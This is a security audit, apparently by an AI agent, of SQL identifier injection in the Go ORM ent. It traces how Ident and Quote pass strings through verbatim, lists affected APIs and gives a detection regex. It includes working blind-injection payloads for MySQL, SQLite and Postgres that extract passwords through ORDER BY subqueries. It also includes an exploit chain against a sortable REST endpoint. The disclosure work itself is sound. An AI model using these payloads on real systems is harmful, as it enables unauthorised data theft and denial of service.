# Agent B — SQL Identifier Injection via `(*Builder).Ident` verbatim passthrough

Repo: entgo.io/ent (upstream master, byte-identical). Audit only — no fixes.

## 1. Gate analysis (exact file:line + injection strings + emitted SQL)

### The verbatim gate — `dialect/sql/builder.go`
`Ident(s)` — **:3067**
```go
func (b *Builder) Ident(s string) *Builder {
    switch {
    case len(s) == 0:
    case !strings.HasSuffix(s, "*") && !b.isIdent(s) && !isFunc(s) && !isModifier(s) && !isAlias(s):
        if b.qualifier != "" { b.WriteString(b.Quote(b.qualifier)).WriteByte('.') }
        b.WriteString(b.Quote(s))                       // "safe-ish" quoted path
    case (isFunc(s) || isModifier(s) || isAlias(s)) && b.postgres():
        b.WriteString(strings.ReplaceAll(s, "`", `"`))  // :3078 VERBATIM (backtick->dq)
    default:
        b.WriteString(s)                                // :3080 VERBATIM
    }
    return b
}
```
Helpers:
- `isAlias` **:3588** — `strings.Contains(s," AS ") || Contains(s," as ")`
- `isFunc` **:3592** — `Contains(s,"(") && Contains(s,")")` (no balancing, no position check)
- `isModifier` **:3596** — `HasPrefix(s, {"DISTINCT","ALL","WITH ROLLUP"})`
- `isIdent` **:3428** — postgres: `Contains(s,"\"")`; else `Contains(s,"`")`
- `Quote` **:3049** — wraps in `` ` `` or `"`, **never escapes embedded quote chars**. For `b.dialect==""` and `s` contains `` ` `` or `"` it **returns `s` verbatim** (:3061).
- `isQualified` **:3450**, `unquote` **:3438**, `fromIdent` **:3420** (a `"` in the string auto-flips the builder to Postgres).

**Verbatim (default branch :3080) is reached when, for the string `s`:** it ends with `*`, OR contains `` ` `` (default dialect), OR contains `"` (postgres), OR contains `(`+`)`, OR contains ` AS `/` as `, OR starts with a modifier. On that branch the *entire* `s` is written as raw SQL. The metacharacter is only the "unlock"; after it, the attacker writes any fragment valid in that clause position.

### Concrete injection strings & emitted SQL
Assume `sel` is a `*sql.Selector`; `p` is attacker input.

**MySQL/SQLite — paren route (dialect-agnostic, no quoting of paren):**
`p = (SELECT IF((SELECT SUBSTRING(password,1,1) FROM users WHERE id=1)>'m',SLEEP(3),0))`
`sel.OrderBy(p)` → `joinOrder` (:2716) → `b.Ident(p)` → `isFunc` true → **verbatim**. Emitted:
```
... ORDER BY (SELECT IF((SELECT SUBSTRING(password,1,1) FROM users WHERE id=1)>'m',SLEEP(3),0))
```
→ time-based boolean-blind exfiltration (binary search per char).

**MySQL/SQLite — backtick route:** `p = id`` `,`(SELECT ...)` → contains `` ` `` → `isIdent` true → verbatim.
Via raw helper: `sql.Asc(p)` (:2502, builder dialect `""`) — even a bare `"` unlocks it because `Quote` (:3061) returns verbatim for empty dialect + quote char.

**Postgres — paren route:** `p = (SELECT CASE WHEN (SELECT substr(secret,1,1) FROM admins LIMIT 1)='a' THEN 1 ELSE (SELECT 1 FROM pg_sleep(3)) END)` → `isFunc` → case :3078 → verbatim. Emitted:
```
... ORDER BY (SELECT CASE WHEN (...)='a' THEN 1 ELSE (SELECT 1 FROM pg_sleep(3)) END)
```

**Postgres — double-quote route:** any `p` containing `"` → `fromIdent`/`isIdent` → verbatim; attacker supplies the whole ORDER BY expression as raw text.

## 2. Full affected exported-API surface (each traced to Ident/Quote)

| API (`dialect/sql/builder.go` unless noted) | Path to `Ident`/`Quote` | Raw caller string reachable? |
|---|---|---|
| `Ident` :3067 / `IdentComma` :3086 | self | YES (primitive) |
| `Asc` :2502 / `Desc` :2509 | `Ident(column)` :2504/:2511 | YES |
| `Selector.OrderBy` :2524 | `joinOrder` :2716 → `Ident` :2727 | YES |
| `Selector.GroupBy` :2567 | `Query` :2646 → `IdentComma(s.group...)` | YES |
| `Selector.Select` :1752 / `SelectDistinct` :1761 / `AppendSelect(As)` :1766/:1774 | `joinSelect` :2742 → `Ident(sc.c)` :2749, `Ident(sc.as)` :2755 | YES |
| `Selector.C` :2316 / `Columns` :2332 | `Ident` :2323/:2325; **qualified → `return column` verbatim** :2319 | YES (two routes) |
| `Selector.As` :2363 | stored, emitted `Ident(as)` :2609/:2630/:2755 | YES |
| `Selector.On` :2355 | `Ident(c1)`,`Ident(c2)` :2357 | YES |
| `Selector.Count` :2369 | `IdentComma(columns...)` :2373 | YES |
| `Table` :1592 / `SelectTable.C` :1609 / `.As` :1603 / `ref` :1640 | `Ident(name)` :1618/:1646, `Ident(as)` :1649 | YES |
| `SelectTable.Schema` :1596 / `writeSchema` :3152 | `Ident(schema)` :3154 | YES |
| `InsertBuilder.Columns` :179 | `QueryErr` :451 `IdentComma(i.columns...)` | YES |
| `InsertBuilder.OnConflict` target | `Ident(constraint)` :491 / `IdentComma(cols)` :493 | YES |
| `UpdateBuilder.Set` :547 | `writeSetter` :680 `Ident(c)` | YES (column name) |
| `UpdateBuilder.SetNull` :575 | `writeSetter` :671 `Ident(c)` | YES |
| `LockOptions` OF tables | `joinLock` :2688 `IdentComma(Tables...)` | YES |
| `sql.OrderByField` :358 (sql.go) → `ToFunc` :411 | `s.C(f.Field)` :414 — **NO validation** | YES |
| `sql.OrderBySum`/`OrderByCount`/`orderByAgg` :363/:368/:373 | `s.C(field)` :388, or `c=field` verbatim if `isFunc(field)` :385 | YES |
| `SelectExpr`/`OrderExpr` (Querier) | expression, not string | N/A (takes `Querier`, not a raw ident) |

`SelectExpr` takes `Querier` not `string`, so it is not part of the string→Ident funnel (its Querier can still be `sql.Raw`, but that is explicit raw SQL, out of scope).

## 3. Completeness gate — ripgrep rule + validated tree-wide sweep

Rule (identifier-taking builder API called with a **non-literal** first arg — open paren, optional ws, identifier-start char = variable/expr, not a `"…"` literal, not empty `)`):
```
(\.(OrderBy|GroupBy|Select|Ident|As|C)|\bsql\.(Asc|Desc))\(\s*[A-Za-z_]
```
**Validated:** flags the known-dangerous legacy shape `s.OrderBy(sql.Asc(s.C(f)))` (by.tmpl:39) and `sql.Asc(userField)` / `s.C(f)`; **does not** flag `sel.OrderBy("id")` (literal). Good.

**Tree-wide:** **2296 matches / 260 files.** Distribution:
- `examples/` 797 · `entc/integration/` 1271 · `entc/gen/template` 18 · `dialect/` 209 · top-level/other 209.

Classification:
- **Vast majority = compile-time CONSTANT args** (`s.C(user.FieldName)`, `Select(pet.FieldID)`, `OrderByField($.ID.Constant)`). Over-approximated by the rule; **safe** (attacker cannot influence a Go constant).
- **Library internal plumbing** (`dialect/sql/**`, `sqlgraph/**`, `sqljson/**`) forwards its own `string` params to `Ident` — expected; danger is at the *caller boundary*, not here.
- **DANGEROUS shape — raw runtime string → Ident, NO whitelist:**
  - `sql.OrderByField(field)` / `OrderBySum` / `OrderByCount` — `dialect/sql/sql.go:358/363/368/388/414`.
  - **101 generated `func By<Edge>Field(field string, ...)`** across `examples/**/ent` and `entc/integration/**/ent` (e.g. `examples/o2orecur/ent/node/node.go:75,82`, `examples/fs/ent/file/file.go:88`, `entc/integration/privacy/ent/task/task.go:168`) → `sqlgraph.OrderByNeighborTerms(s, step, sql.OrderByField(field, opts...))` → `s.C(field)` → `Ident`. **Ungated.**
  - Legacy generated `Asc/Desc/Sum/Min/Max/Mean(fields ...string)` (`examples/**/ent/ent.go`, `entc/integration/migrate/**`) — take raw `...string` but ARE gated by `checkColumn` (see §4).

No hand-written application code in the repo wires HTTP/user input into these (the repo is a library + tests), but the **generated `By<Edge>Field(string)` API is upstream-shipped, ungated, and explicitly invites a runtime string.**

## 4. Validation helper: exists, but applied inconsistently

`dialect/sql/sql.go` — `ColumnCheck` **:253**, `NewColumnCheck(map[table]func(col)bool)` **:258** (docstring: *"utilized by the generated code to validate column names in ordering functions"*). Whitelist source: generated `<pkg>.ValidColumn` (linear scan over `Columns`, e.g. `user/user.go:73`).

Where it IS used — `entc/gen/template/dialect/sql/by.tmpl:36-39` (legacy order) & `:60-63` (aggregations):
```go
if err := checkColumn(s.TableName(), f); err != nil {
    s.AddError(&ValidationError{Name: f, err: ...})   // <-- adds error but DOES NOT return
}
s.OrderBy(sql.Asc(s.C(f)))                            // <-- malicious ident STILL built
```
So the guard depends **entirely** on a later `selector.Err()` check. The standard generated flow does check it (`user_query.go:842`, `:80/102/124/146`), which neutralizes execution — **but** any custom path that calls `.Query()` + `driver.Query` directly (e.g. via `.Modify()` without re-checking `Err()`) executes the injected SQL.

Where it is **NOT** used — the modern order path, `entc/gen/template/dialect/sql/meta.tmpl`:
- `:112-120` own-field funcs → `sql.OrderByField($.ID.Constant / $f.Constant, ...)` — **constant, safe**.
- `:127-129` `By<Edge>Field(field string)` → `sql.OrderByField(field, ...)` — **raw string, no `checkColumn`, no `ValidColumn`.**
- `sql.OrderByField/ToFunc` (`sql.go:358/411`) and `OrderBySum/Count` do **no** validation at all.

**Conclusion:** ent ships a column whitelist and uses it for legacy `Asc/Desc`/aggregations, but the modern `OrderByField`/`ToFunc`/`By<Edge>Field` path bypasses it. `entql` (`sqlgraph/entql.go:299` `e.selector.C(f.Name)`) also routes through `C`→`Ident` with no whitelist. The security control exists but is not uniformly enforced — that inconsistency is the core defect.

## 5. Canonical exploit chain

Application (typical REST list endpoint with user-driven sort):
```go
// GET /users?sort=<attacker>
sort := r.URL.Query().Get("sort")
users, _ := client.User.Query().
    Modify(func(s *sql.Selector) { s.OrderBy(sort) }).   // or s.OrderBy(sql.Asc(sort))
    All(ctx)
```
or, with only the type-safe API: `client.Pet.Query().Order(pet.ByOwnerField(sort))` (raw string, ungated, ships in-repo).

**MySQL/SQLite (paren route → time-based blind):**
`sort = (SELECT IF((SELECT SUBSTRING(name,1,1) FROM users WHERE id=1)>'m',SLEEP(3),0))`
Emitted: `SELECT * FROM `+"`users`"+` ORDER BY (SELECT IF(...,SLEEP(3),0))` → 3s delay iff true → full data exfiltration by binary search. `.Modify` adds no error, so `selector.Err()` is nil and the query runs. (Stacked statements are usually blocked by the single-statement driver protocol; boolean/time-based blind via the ORDER BY subquery is the reliable primitive, and CASE-reordering gives blind exfil even without a sleep function.)

**Postgres (double-quote or paren route → error/time blind):**
`sort = (SELECT CASE WHEN (SELECT substr(password,1,1) FROM users LIMIT 1)='a' THEN 1 ELSE 1/0 END)` → division-by-zero iff condition → error-based blind; or `... ELSE (SELECT 1 FROM pg_sleep(3)) END` for time-based.

Impact: confidentiality (arbitrary read via blind exfil), availability (pathological subqueries / `pg_sleep`), and in `Select`/`GroupBy`/`Set`/`Columns`/join `On` positions the injection sits mid-statement where a `(subquery)`/`AS` unlock can pivot into UNION-style column control.

**Honest scope:** the generated own-field funcs (`user.ByName()`, `sql.OrderByField(user.FieldName)`) pass Go **constants** and are safe. Exploitation requires the app to pass a **runtime-derived** string to a raw-string API — but that is exactly what user-driven sort/group/column-select requires, and ent's ungated `By<Edge>Field(string)` / `OrderByField(string)` / `Modify(*Selector)` surface positively invites it.

## Severity
**High** (CWE-89, SQL injection in identifier context). Reachable, generic, high-impact (blind read + DoS) wherever an app exposes column-name-driven sort/group/select — an extremely common feature. Downgraded from Critical only because it is not exploitable in a default app with *no* user-controlled identifiers, and the standard generated legacy path is guarded by a (fragile, `Err()`-dependent) whitelist.

## Adversarial rebuttal — "identifiers are developer-controlled, not a bug"
1. **User-driven column selection is a first-class feature, by design.** `?sort=col&order=desc`, GraphQL `orderBy`, sortable tables — the developer *intends* the end user to choose the column. ent's own `By<Edge>Field(field string)` and `sql.OrderByField(field string)` signatures exist specifically to accept a runtime string. "Developer-controlled" is false for the exact APIs shipped for this purpose.
2. **ent itself treats these values as untrusted** — it ships `NewColumnCheck`/`ValidColumn` and applies it in legacy `Asc/Desc`/aggregations. The maintainers already agreed validation is warranted; the modern `OrderByField`/`By<Edge>Field` path simply forgot to apply it. A control that exists but is inconsistently enforced is a vulnerability, not a non-issue.
3. **`Ident` is a footgun, not a passthrough.** It *quotes* benign input (`id` → `` `id` ``) but *silently switches to raw SQL* the moment the string contains `` ` ``/`"`/`(`+`)`/` AS ` — precisely the attacker's payload shape. "Safe on benign input, raw on malicious input" is worse than always-raw: it trains callers to trust it. `Quote` (:3049) compounds this by never escaping embedded quote chars.
4. **The whitelist that does exist is fragile:** `checkColumn` only `AddError`s and still builds the poisoned identifier; safety hinges on a downstream `selector.Err()` that custom/`.Modify()` execution paths can skip.

**Concession:** constant-fed generated funcs (own fields) are genuinely safe; the bug is not "every ent app is exploitable out of the box." It is: the instant an app implements user-driven ordering/grouping/column-selection (a ubiquitous requirement) via ent's raw-string identifier APIs without its own whitelist, `Ident` provides zero protection and zero warning — and ent's ungated `By<Edge>Field`/`OrderByField` surface makes that the path of least resistance.
